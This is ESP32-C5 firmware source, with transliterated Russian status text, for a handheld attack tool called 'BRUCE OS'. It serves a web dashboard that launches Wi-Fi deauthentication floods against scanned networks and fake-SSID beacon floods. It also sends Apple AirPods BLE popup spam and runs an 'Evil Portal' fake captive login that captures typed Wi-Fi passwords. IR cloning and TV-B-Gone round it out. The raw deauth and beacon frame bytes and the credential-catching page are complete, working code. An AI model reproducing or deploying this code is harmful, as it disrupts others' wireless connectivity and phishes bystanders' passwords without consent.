#include <IRremote.hpp>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <NimBLEDevice.h>
#include "esp_wifi.h"

// --- ПИНЫ ESP32-C5 SUPERMINI ---
#define IR_RX_PIN    1
#define IR_TX_PIN    0
#define BTN_NEXT     12  // Кнопка 1: Листать слоты (RXD)
#define BTN_SEL      11  // Кнопка 2: Выстрел / Длинное = TV-B-Gone (TXD)
#define BTN_VGND     10  // Виртуальный минус для кнопок

WebServer server(80);
DNSServer dnsServer;
Preferences prefs;

String lastStatus = "BRUCE OS C5 GOTOV K RABOTE";
String activeMode = "IDLE";
String portalPass = "";
int activeSlot = 0;

struct SavedIR {
  char title[12];
  char sub[24];
  IRData data;
  bool valid;
};

#define MAX_SLOTS 10
SavedIR slots[MAX_SLOTS];
int slotCount = 0;

struct TvCode {
  const char* brand;
  uint8_t proto;
  uint16_t addr;
  uint16_t cmd;
};

const TvCode tvCodes[] = {
  {"SAMSUNG", 2, 0x0707, 0x02},
  {"LG TV",   1, 0x04,   0x08},
  {"SONY",    3, 0x01,   0x15},
  {"XIAOMI",  1, 0x00FF, 0x00},
  {"PHILIPS", 1, 0x00,   0x0C},
  {"TCL/BBK", 1, 0x00BF, 0x00},
  {"HISENSE", 1, 0x00BF, 0x0D},
  {"TOSHIBA", 1, 0x40BF, 0x12},
  {"SUPRA",   1, 0x00FF, 0x12},
  {"MYSTERY", 1, 0x00FF, 0x48}
};
const int TV_COUNT = sizeof(tvCodes) / sizeof(tvCodes[0]);

bool beaconRunning = false;
bool deauthRunning = false;
bool bleRunning = false;
bool portalRunning = false;
unsigned long packetCounter = 0;
NimBLEAdvertising *pBleAdv = nullptr;

uint8_t targetBssid[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
int targetChannel = 1;
String targetSsid = "ALL TARGETS";

void saveToFlash() {
  prefs.begin("bruce_ir", false);
  prefs.putInt("count", slotCount);
  prefs.putBytes("slots", slots, sizeof(slots));
  prefs.end();
}

void loadFromFlash() {
  prefs.begin("bruce_ir", true);
  slotCount = prefs.getInt("count", 0);
  if (slotCount < 0 || slotCount > MAX_SLOTS) slotCount = 0;
  if (slotCount > 0) prefs.getBytes("slots", slots, sizeof(slots));
  prefs.end();
}

void clearFlash() {
  slotCount = 0;
  activeSlot = 0;
  memset(slots, 0, sizeof(slots));
  prefs.begin("bruce_ir", false);
  prefs.clear();
  prefs.end();
}

void stopAllAttacks() {
  if (beaconRunning || deauthRunning) {
    esp_wifi_set_promiscuous(false);
    beaconRunning = false;
    deauthRunning = false;
  }
  if (bleRunning) {
    if (pBleAdv) pBleAdv->stop();
    NimBLEDevice::deinit(false);
    pBleAdv = nullptr;
    bleRunning = false;
  }
  if (portalRunning) {
    dnsServer.stop();
    WiFi.softAP("BRUCE-C5", "12345678");
    portalRunning = false;
  }
  activeMode = "IDLE";
}

void recordSignal() {
  stopAllAttacks();
  if (slotCount >= MAX_SLOTS) {
    lastStatus = "PAMYAT POLNA [10/10]! OCHISTI SLOTY";
    return;
  }
  IrReceiver.resume();
  unsigned long start = millis();
  while (millis() - start < 8000) {
    if (IrReceiver.decode()) {
      if (IrReceiver.decodedIRData.protocol == UNKNOWN || IrReceiver.decodedIRData.numberOfBits == 0) {
        IrReceiver.resume();
        lastStatus = "OSHIBKA: NEIZVESTNYY SIGNAL";
        return;
      }
      slots[slotCount].data = IrReceiver.decodedIRData;
      slots[slotCount].valid = true;
      String proto = getProtocolString(IrReceiver.decodedIRData.protocol);
      proto.toUpperCase();
      if (proto.length() > 8) proto = proto.substring(0, 8);
      strncpy(slots[slotCount].title, proto.c_str(), sizeof(slots[slotCount].title) - 1);
      slots[slotCount].title[sizeof(slots[slotCount].title) - 1] = '\0';
      snprintf(slots[slotCount].sub, sizeof(slots[slotCount].sub), "CMD: 0x%X (%db)",
               (unsigned int)IrReceiver.decodedIRData.command, IrReceiver.decodedIRData.numberOfBits);

      activeSlot = slotCount;
      slotCount++;
      saveToFlash();
      IrReceiver.resume();
      lastStatus = "SOHRANENO: " + String(slots[activeSlot].title) + " " + String(slots[activeSlot].sub);
      return;
    }
    delay(20);
  }
  lastStatus = "TAYMAUT 8s: PULT NE NAZHAT";
}

void sendSignal(int idx) {
  if (idx < 0 || idx >= slotCount || !slots[idx].valid) return;
  activeSlot = idx;
  IrSender.write(&slots[idx].data, 3);
  lastStatus = "IR FIRE -> [" + String(idx + 1) + "] " + String(slots[idx].title);
}

void runTvBGone() {
  stopAllAttacks();
  for (int i = 0; i < TV_COUNT; i++) {
    if (tvCodes[i].proto == 1) IrSender.sendNEC(tvCodes[i].addr, tvCodes[i].cmd, 2);
    else if (tvCodes[i].proto == 2) IrSender.sendSamsung(tvCodes[i].addr, tvCodes[i].cmd, 2);
    else if (tvCodes[i].proto == 3) IrSender.sendSony(tvCodes[i].addr, tvCodes[i].cmd, 3, 12);
    delay(180);
  }
  lastStatus = "TV-B-GONE: ATAKOVANO 10 BRENDOV TV!";
}
String scanWifiJson() {
  int n = WiFi.scanNetworks();
  String res = "[";
  for (int i = 0; i < n; i++) {
    if (i > 0) res += ",";
    String s = WiFi.SSID(i);
    s.replace("\"", "'");
    if (s.length() == 0) s = "<HIDDEN>";
    int ch = WiFi.channel(i);
    res += "{\"ssid\":\"" + s + "\",\"bssid\":\"" + WiFi.BSSIDstr(i) + "\",\"ch\":" + String(ch) +
           ",\"band\":\"" + String(ch > 14 ? "5G" : "2.4G") +
           "\",\"rssi\":" + String(WiFi.RSSI(i)) + "}";
  }
  res += "]";
  WiFi.scanDelete();
  return res;
}

String buildHtml() {
  String h = R"rawliteral(<!DOCTYPE html><html><head><meta charset='utf-8'>
<meta name='viewport' content='width=device-width,initial-scale=1,maximum-scale=1'>
<title>BRUCE OS // ESP32-C5</title>
<style>
:root{--bg:#09090b;--card:#141419;--pri:#ff6a00;--sec:#ffb703;--txt:#f4f4f6;--mut:#8e8e98;--red:#ff3b30;--grn:#30d158;}
*{box-sizing:border-box;font-family:'Courier New',monospace;}
body{background:var(--bg);color:var(--txt);margin:0;padding:12px;max-width:520px;margin:auto;}
.top{background:linear-gradient(135deg,#ff6a00,#ff9500);color:#000;padding:12px 14px;border-radius:12px;display:flex;align-items:center;justify-content:space-between;box-shadow:0 4px 20px rgba(255,106,0,.35);}
.top h1{margin:0;font-size:18px;letter-spacing:1px;font-weight:900;}
.badge{background:#000;color:var(--pri);padding:3px 8px;border-radius:6px;font-size:11px;font-weight:bold;}
.oled{background:#050811;border:2px solid #2b354f;border-radius:12px;padding:12px;margin:12px 0;position:relative;overflow:hidden;box-shadow:inset 0 0 18px rgba(0,180,255,.15);}
.oled-top{color:#ffd60a;font-size:12px;font-weight:bold;border-bottom:1px solid #1e2942;padding-bottom:6px;margin-bottom:8px;display:flex;justify-content:space-between;}
.oled-body{color:#38bdf8;font-size:14px;font-weight:bold;min-height:38px;display:flex;align-items:center;gap:10px;}
.fin{width:34px;height:24px;animation:swim 2.4s ease-in-out infinite;flex-shrink:0;}
@keyframes swim{0%,100%{transform:translateX(0) rotate(-3deg);}50%{transform:translateX(8px) rotate(4deg);}}
.grid{display:grid;grid-template-columns:1fr 1fr;gap:10px;margin:12px 0;}
.tile{background:var(--card);border:1.5px solid #272730;border-radius:12px;padding:12px;text-align:left;color:var(--txt);text-decoration:none;display:flex;flex-direction:column;gap:6px;cursor:pointer;transition:.15s;}
.tile:active{transform:scale(.97);border-color:var(--pri);}
.tile.on{border-color:var(--grn);box-shadow:0 0 14px rgba(48,209,88,.25);}
.tile.red-on{border-color:var(--red);box-shadow:0 0 14px rgba(255,59,48,.3);}
.tile svg{width:24px;height:24px;stroke:var(--pri);fill:none;stroke-width:2;}
.tile b{font-size:13px;color:#fff;}
.tile span{font-size:11px;color:var(--mut);}
.sec-title{color:var(--pri);font-size:13px;font-weight:bold;margin:14px 0 8px;display:flex;justify-content:space-between;align-items:center;}
.btn-full{display:block;width:100%;padding:13px;background:var(--pri);color:#000;font-weight:900;border:none;border-radius:10px;text-align:center;text-decoration:none;font-size:14px;margin-bottom:10px;}
.slot{background:var(--card);border:1.5px solid #272730;border-radius:10px;padding:10px 12px;margin-bottom:8px;display:flex;justify-content:space-between;align-items:center;}
.slot.sel{border-color:var(--pri);}
.fire{background:var(--pri);color:#000;padding:8px 14px;border-radius:8px;text-decoration:none;font-weight:900;font-size:13px;}
.scan-box{background:var(--card);border:1px solid #272730;border-radius:10px;padding:10px;margin-top:8px;display:none;}
.net{display:flex;justify-content:space-between;align-items:center;padding:7px 0;border-bottom:1px solid #222;font-size:12px;gap:6px;}
.d-btn{background:var(--red);color:#fff;padding:5px 8px;border-radius:6px;text-decoration:none;font-weight:bold;font-size:11px;white-space:nowrap;}
</style></head><body>

<div class='top'>
  <div><h1>BRUCE OS</h1><div style='font-size:11px;font-weight:bold'>ESP32-C5 DUAL-BAND EDITION</div></div>
  <span class='badge'>2.4 + 5 GHz</span>
</div>

<div class='oled'>
  <div class='oled-top'><span>MODE: )rawliteral" + activeMode + R"rawliteral(</span><span>PKTS: <b id='pkts'>)rawliteral" + String(packetCounter) + R"rawliteral(</b></span></div>
  <div class='oled-body'>
    <svg class='fin' viewBox='0 0 36 24'><path d='M2 22 C10 22, 16 12, 24 2 C22 10, 24 17, 34 22 Z' fill='#38bdf8'/></svg>
    <div>)rawliteral" + lastStatus + (portalPass.length() > 0 ? "<br><span style='color:#30d158'>PASS: " + portalPass + "</span>" : "") + R"rawliteral(</div>
  </div>
</div>

<div class='grid'>
  <div class='tile' onclick='scanWifi()'>
    <svg viewBox='0 0 24 24'><path d='M5 12.55a11 11 0 0 1 14.08 0M1.42 9a16 16 0 0 1 21.16 0M8.53 16.11a6 6 0 0 1 6.95 0M12 20h.01'/></svg>
    <b>WIFI SCANNER</b><span>Scan 2.4 & 5 GHz</span>
  </div>
  <a class='tile )rawliteral" + String(deauthRunning ? "red-on" : "") + R"rawliteral(' href='/deauth'>
    <svg viewBox='0 0 24 24'><polygon points='13 2 3 14 12 14 11 22 21 10 12 10 13 2'/></svg>
    <b>DEAUTH FLOOD</b><span>)rawliteral" + String(deauthRunning ? "STOP (" + targetSsid + ")" : "Kick Wi-Fi Clients") + R"rawliteral(</span>
  </a>
  <a class='tile )rawliteral" + String(beaconRunning ? "on" : "") + R"rawliteral(' href='/beacon'>
    <svg viewBox='0 0 24 24'><circle cx='12' cy='12' r='2'/><path d='M16.24 7.76a6 6 0 0 1 0 8.49m-8.48-.01a6 6 0 0 1 0-8.49m11.31-2.82a10 10 0 0 1 0 14.14m-14.14 0a10 10 0 0 1 0-14.14'/></svg>
    <b>BEACON FLOOD</b><span>)rawliteral" + String(beaconRunning ? "ACTIVE (TAP STOP)" : "Fake Wi-Fi Spam") + R"rawliteral(</span>
  </a>
  <a class='tile )rawliteral" + String(bleRunning ? "on" : "") + R"rawliteral(' href='/ble'>
    <svg viewBox='0 0 24 24'><polyline points='6.5 6.5 17.5 17.5 12 23 12 1 17.5 6.5 6.5 17.5'/></svg>
    <b>BLE SPAM</b><span>)rawliteral" + String(bleRunning ? "ACTIVE (TAP STOP)" : "Apple AirPods Popup") + R"rawliteral(</span>
  </a>
</div>

<a class='tile )rawliteral" + String(portalRunning ? "on" : "") + R"rawliteral(' style='flex-direction:row;align-items:center;justify-content:space-between;margin-bottom:10px;' href='/portal'>
  <div style='display:flex;align-items:center;gap:10px;'>
    <svg viewBox='0 0 24 24'><rect x='3' y='11' width='18' height='11' rx='2'/><path d='M7 11V7a5 5 0 0 1 10 0v4'/></svg>
    <div><b>EVIL PORTAL (CAPTIVE LOGIN)</b><br><span>)rawliteral" + String(portalRunning ? "ACTIVE: Free_WiFi_5G_Login (TAP STOP)" : "Fake Wi-Fi Password Catcher") + R"rawliteral(</span></div>
  </div>
</a>

<div id='scanBox' class='scan-box'></div>

<div class='sec-title'><span>IR CLONER & TV-B-GONE</span><span>[)rawliteral" + String(slotCount) + R"rawliteral(/10]</span></div>
<div style='display:grid;grid-template-columns:1fr 1fr;gap:8px;'>
  <a class='btn-full' href='/rec'>[+] ZAPISAT PULT</a>
  <a class='btn-full' style='background:#1c1c24;color:var(--pri);border:1.5px solid var(--pri);' href='/tvbgone'>[!] TV-B-GONE</a>
</div>
)rawliteral";

  for (int i = 0; i < slotCount; i++) {
    h += "<div class='slot " + String(i == activeSlot ? "sel" : "") + "'>";
    h += "<div><b>" + String(i + 1) + ". " + String(slots[i].title) + "</b><br>";
    h += "<span style='font-size:11px;color:var(--mut)'>" + String(slots[i].sub) + "</span></div>";
    h += "<a class='fire' href='/fire?id=" + String(i) + "'>FIRE</a></div>";
  }

  if (slotCount > 0) {
    h += "<a class='btn-full' style='background:transparent;color:var(--red);border:1px solid var(--red);margin-top:8px;' href='/clear'>[X] OCHISTIT SLOTY</a>";
  }

  h += R"rawliteral(<script>
function scanWifi(){
  const b=document.getElementById('scanBox');
  b.style.display='block';
  b.innerHTML='<div style="color:#ff6a00">Skaniruyu 2.4GHz + 5GHz...</div>';
  fetch('/scan').then(r=>r.json()).then(d=>{
    if(!d.length){b.innerHTML='Setey ne naydeno';return;}
    b.innerHTML=d.map(function(n){return "<div class='net'><div><b>"+n.ssid+"</b><br><span style='color:#8e8e98'>"+n.band+" CH:"+n.ch+" ("+n.rssi+"dBm)</span></div><a class='d-btn' href='/deauth?bssid="+n.bssid+"&ch="+n.ch+"&ssid="+encodeURIComponent(n.ssid)+"'>DEAUTH</a></div>";}).join('');
  });
}
setInterval(function(){
  fetch('/stat').then(r=>r.text()).then(t=>{
    const el=document.getElementById('pkts');
    if(el) el.innerText=t;
  }).catch(()=>{});
}, 1500);
</script></body></html>)rawliteral";
  return h;
}
void parseBssid(const String &str, uint8_t *mac) {
  int values[6];
  if (sscanf(str.c_str(), "%x:%x:%x:%x:%x:%x",
             &values[0], &values[1], &values[2],
             &values[3], &values[4], &values[5]) == 6) {
    for (int i = 0; i < 6; i++) mac[i] = (uint8_t)values[i];
  }
}

void tickBackgroundAttacks() {
  if (beaconRunning) {
    const char* ssids[] = {
      "FREE_WIFI_5G", "FBI_Surveillance_Van", "RickRoll_5GHz",
      "Virus_Loading_99%", "BRUCE_C5_NODE", "Starlink_Free_AP"
    };
    uint8_t pkt[128] = {
      0x80,0x00,0x00,0x00, 0xff,0xff,0xff,0xff,0xff,0xff,
      0x01,0x02,0x03,0x04,0x05,0x06, 0x01,0x02,0x03,0x04,0x05,0x06,
      0xc0,0x6c, 0x83,0x51,0xf7,0x8f,0x0f,0x00,0x00,0x00,
      0x64,0x00,0x01,0x04,0x00
    };
    const char* name = ssids[packetCounter % 6];
    uint8_t len = strlen(name);
    pkt[10] = pkt[16] = random(256);
    pkt[11] = pkt[17] = random(256);
    pkt[37] = len;
    memcpy(&pkt[38], name, len);
    int total = 38 + len;
    pkt[total++] = 0x01; pkt[total++] = 0x04;
    pkt[total++] = 0x82; pkt[total++] = 0x84; pkt[total++] = 0x8b; pkt[total++] = 0x96;
    if (esp_wifi_80211_tx(WIFI_IF_STA, pkt, total, false) == ESP_OK) {
      packetCounter++;
    }
    delay(12);
  }

  if (deauthRunning) {
    uint8_t deauthPkt[26] = {
      0xC0, 0x00, 0x3A, 0x01,
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
      0x00, 0x00, 0x07, 0x00
    };
    memcpy(&deauthPkt[10], targetBssid, 6);
    memcpy(&deauthPkt[16], targetBssid, 6);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);
    if (esp_wifi_80211_tx(WIFI_IF_STA, deauthPkt, sizeof(deauthPkt), false) == ESP_OK) {
      packetCounter++;
    }
    delay(8);
  }

  if (bleRunning && pBleAdv) {
    uint8_t appleData[] = {
      0x1e,0xff,0x4c,0x00,0x07,0x19,0x07,0x0e,0x20,0x75,
      0xaa,0x30,0x01,0x00,0x00,0x45,0x12,0x12,0x12,0x00,
      0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00
    };
    NimBLEAdvertisementData advData;
    appleData[7] = (random(2) == 0) ? 0x0e : 0x02;
    advData.addData(appleData, sizeof(appleData));
    pBleAdv->setAdvertisementData(advData);
    pBleAdv->start();
    delay(65);
    pBleAdv->stop();
    packetCounter++;
  }

  if (portalRunning) {
    dnsServer.processNextRequest();
  }
}

void setup() {
  pinMode(BTN_VGND, OUTPUT);
  digitalWrite(BTN_VGND, LOW);
  pinMode(BTN_NEXT, INPUT_PULLUP);
  pinMode(BTN_SEL, INPUT_PULLUP);

  loadFromFlash();

  IrReceiver.begin(IR_RX_PIN, DISABLE_LED_FEEDBACK);
  IrSender.begin(IR_TX_PIN);

  WiFi.mode(WIFI_AP_STA);
  WiFi.softAP("BRUCE-C5", "12345678");

  server.on("/", []() { server.send(200, "text/html", buildHtml()); });
  server.on("/stat", []() { server.send(200, "text/plain", String(packetCounter)); });
  server.on("/scan", []() { server.send(200, "application/json", scanWifiJson()); });

  server.on("/deauth", []() {
    if (deauthRunning && !server.hasArg("bssid")) {
      stopAllAttacks();
      lastStatus = "DEAUTH OSTANOVLEN";
    } else {
      stopAllAttacks();
      packetCounter = 0;
      if (server.hasArg("bssid")) {
        parseBssid(server.arg("bssid"), targetBssid);
        targetChannel = server.hasArg("ch") ? server.arg("ch").toInt() : 1;
        targetSsid = server.arg("ssid") ? server.arg("ssid") : "TARGET";
      } else {
        memset(targetBssid, 0xFF, 6);
        targetChannel = 1;
        targetSsid = "BROADCAST";
      }
      esp_wifi_set_promiscuous(true);
      deauthRunning = true;
      activeMode = "DEAUTH FLOOD";
      lastStatus = "DEAUTH -> " + targetSsid + " (CH:" + String(targetChannel) + ")";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.on("/beacon", []() {
    if (beaconRunning) {
      stopAllAttacks();
      lastStatus = "BEACON FLOOD OSTANOVLEN";
    } else {
      stopAllAttacks();
      packetCounter = 0;
      esp_wifi_set_promiscuous(true);
      beaconRunning = true;
      activeMode = "BEACON FLOOD";
      lastStatus = "BEACON SPAM ZAPUSHEN!";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.on("/ble", []() {
    if (bleRunning) {
      stopAllAttacks();
      lastStatus = "BLE SPAM OSTANOVLEN";
    } else {
      stopAllAttacks();
      packetCounter = 0;
      NimBLEDevice::init("BruceC5");
      pBleAdv = NimBLEDevice::getAdvertising();
      bleRunning = true;
      activeMode = "BLE SPAM";
      lastStatus = "APPLE AIRPODS SPAM IDET!";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.on("/portal", []() {
    if (portalRunning) {
      stopAllAttacks();
      lastStatus = "EVIL PORTAL ZAKRYT";
    } else {
      stopAllAttacks();
      WiFi.softAP("Free_WiFi_5G_Login");
      dnsServer.start(53, "*", WiFi.softAPIP());
      portalRunning = true;
      activeMode = "EVIL PORTAL";
      lastStatus = "SET: Free_WiFi_5G_Login";
    }
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.onNotFound([]() {
    if (portalRunning) {
      if (server.hasArg("pass")) {
        portalPass = server.arg("pass");
        lastStatus = "PEREHVACHEN PAROL!";
      }
      String p = "<html><body style='background:#0b0b0d;color:#ff6a00;font-family:sans-serif;text-align:center;padding:30px'>";
      p += "<h2>Wi-Fi Login Required</h2><form action='/'>";
      p += "<input name='pass' placeholder='Wi-Fi Password' style='padding:12px;font-size:16px'><br><br>";
      p += "<button style='padding:12px 24px;background:#ff6a00;border:none;font-weight:bold'>CONNECT</button></form></body></html>";
      server.send(200, "text/html", p);
    } else {
      server.sendHeader("Location", "/");
      server.send(303);
    }
  });

  server.on("/rec", []() { recordSignal(); server.sendHeader("Location", "/"); server.send(303); });
  server.on("/tvbgone", []() { runTvBGone(); server.sendHeader("Location", "/"); server.send(303); });
  server.on("/fire", []() {
    if (server.hasArg("id")) sendSignal(server.arg("id").toInt());
    server.sendHeader("Location", "/");
    server.send(303);
  });
  server.on("/clear", []() {
    clearFlash();
    lastStatus = "VSE SLOTY OCHISHENY";
    server.sendHeader("Location", "/");
    server.send(303);
  });

  server.begin();
}

void loop() {
  server.handleClient();
  tickBackgroundAttacks();

  if (digitalRead(BTN_NEXT) == LOW) {
    delay(40);
    if (digitalRead(BTN_NEXT) == LOW) {
      if (slotCount > 0) {
        activeSlot = (activeSlot + 1) % slotCount;
        lastStatus = "VYBRAN SLOT [" + String(activeSlot + 1) + "]: " + String(slots[activeSlot].title);
      }
      while (digitalRead(BTN_NEXT) == LOW) delay(10);
    }
  }

  if (digitalRead(BTN_SEL) == LOW) {
    delay(40);
    if (digitalRead(BTN_SEL) == LOW) {
      unsigned long t0 = millis();
      bool longPress = false;
      while (digitalRead(BTN_SEL) == LOW) {
        if (millis() - t0 > 700) { longPress = true; break; }
        delay(10);
      }
      if (longPress) {
        runTvBGone();
      } else {
        if (slotCount > 0) sendSignal(activeSlot);
        else runTvBGone();
      }
      while (digitalRead(BTN_SEL) == LOW) delay(10);
    }
  }
}
